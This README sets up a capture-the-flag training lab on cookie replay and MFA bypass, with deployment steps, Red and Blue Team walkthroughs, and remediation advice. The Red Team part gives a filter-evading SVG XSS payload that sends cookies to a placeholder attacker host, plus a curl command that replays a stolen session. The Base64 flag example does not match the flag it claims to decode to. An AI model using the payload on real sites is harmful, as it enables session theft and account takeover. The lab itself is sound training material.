# SCENARIO75 — Cookie Reuse & MFA Bypass (Cyber Range Lab)

Self-contained Red vs Blue CTF lab simulating a corporate "Admin Feedback
System" with a flawed session-issuance flow: MFA is enforced at login, but a
stolen post-authentication cookie can be replayed to skip it entirely.

## Architecture

```
┌─────────────────────────────┐        ┌──────────────────────────────┐
│  webapp (Node.js/Express)   │        │  blue-team-ssh (Ubuntu)       │
│  - vulnerable app           │        │  - analyst / blue_team_rocks  │
│  - port 3075 (HTTP)         │        │  - port 2275 (SSH)            │
│  - writes /opt/admin/logs   │──vol──▶│  - reads /opt/admin/logs (ro) │
└─────────────────────────────┘        └──────────────────────────────┘
           shared Docker volume: lab-logs
```

- **webapp**: the vulnerable Node.js app + WAF + log injector, all in one
  container, entrypoint starts the server then seeds `/opt/admin/logs` with a
  deterministic simulated attack timeline.
- **blue-team-ssh**: a separate jump box so the Blue Team gets a realistic
  "SSH into the server and grep the logs" experience without shell access to
  the running app itself.

## Deployment (Proxmox)

1. Spin up a fresh Ubuntu 22.04 VM on your Proxmox host (2 vCPU / 2GB RAM is
   plenty).
2. Copy this repo onto the VM (or clone it) and run the provisioning script:
   ```bash
   chmod +x deploy/proxmox-setup.sh
   ./deploy/proxmox-setup.sh https://github.com/YOUR_ORG/scenario75-lab.git
   ```
   This installs Docker, clones the repo, and runs `docker compose up -d --build`.
3. Confirm services:
   - Web app: `http://<VM_IP>:3075`
   - SSH: `ssh analyst@<VM_IP> -p 2275` (password `blue_team_rocks`)

Manual alternative (if you already have Docker):
```bash
docker compose up -d --build
```

## Red Team Walkthrough

1. **Recon**
   - `curl -I http://<VM_IP>:3075/` → `X-Powered-By: Node.js`
   - `curl http://<VM_IP>:3075/robots.txt` → reveals `/api/verify-mfa` and
     `/dashboard` are "off limits" (which is exactly where to look).
   - View page source of `/` → ASCII-art comment hints at `robots.txt`.

2. **Defense Evasion**
   - `POST /api/feedback` with `<script>alert(1)</script>` → blocked, `403`.
   - `POST /api/feedback` with `document.cookie` in the payload → also
     blocked (WAF filters that keyword too).
   - Bypass with an SVG payload + bracket-notation cookie access:
     ```html
     <svg onload="fetch('http://<ATTACKER_HOST>:4444/collect?c=' + window['docu'+'ment']['coo'+'kie'])">
     ```
     This sails through the WAF and is stored unsanitized.

3. **Initial Access**
   - When an authenticated admin (who already completed `/login` → `/mfa`)
     opens `/dashboard`, the stored payload executes in their browser and
     exfiltrates their `adm_sess` cookie.
   - Replay that cookie directly:
     ```bash
     curl http://<VM_IP>:3075/dashboard -H "Cookie: adm_sess=<stolen_value>"
     ```
   - `/dashboard` accepts it without ever touching `/api/verify-mfa` — MFA
     bypassed via session replay. The response contains the reflected
     payload inside `<div class="xss-payload">` and, deep in the HTML, the
     final flag:
     ```
     SCENARIO75{RED_C00k13_MFA_Byp4ss_0wn3d}
     ```

## Blue Team Walkthrough

1. SSH in: `ssh analyst@<VM_IP> -p 2275`
2. Logs live at `/opt/admin/logs/access.log` and `/opt/admin/logs/error.log`.
3. **Log forensics**: `grep 10.10.14.50 access.log` shows the attacker's full
   footprint (recon → WAF block → bypass → dashboard hit), all with UA
   `Mozilla/5.0`. Baseline admin traffic from `192.168.1.100` provides the
   "normal" noise to filter out.
4. **Threat hunting**: the `18:50:15` entry in `error.log` is the first WAF
   block for `<script>`. Cross-reference — the attacker's IP (`10.10.14.0/24`
   subnet) never appears against `/api/verify-mfa` anywhere in the logs.
5. **Incident response**: the `18:51:55` access.log line carries an unusual
   `X-Forwarded-For` value — a 44-character string that doesn't look like an
   IP. Decoding it as Base64 yields the final Blue Team flag:
   ```bash
   echo 'UEhBTlRPTUdSSUR7QkxVRV9MMGdfSHVudDNyX000c3Qzcn0}' | base64 -d
   ```
   → `SCENARIO75{BLUE_L0G_HUnt3r_M4st3r}`

   The `18:53:10` entry in `error.log` is flagged `CRITICAL` with the message
   `Authentication bypass anomaly` — the clearest single signal that a
   session was reused outside its normal MFA flow.

## Root Cause & Remediation (for presentation)

- Cookies are set `HttpOnly: false`, letting JS read them — should always be
  `HttpOnly: true` in production.
- `/dashboard` trusts the mere *presence* of an `adm_sess` cookie instead of
  validating it server-side against a session store that tracks
  `mfaVerified`, issuing IP/User-Agent, and expiry — sessions should be
  bound and single-context.
- Feedback is rendered without output encoding — classic stored XSS; fix
  with contextual output encoding / a templating engine that auto-escapes.
- The WAF is signature-based and trivially bypassed — real defenses need a
  proper allow-list/sanitization layer (e.g. DOMPurify server-side) rather
  than blocklisting keywords.
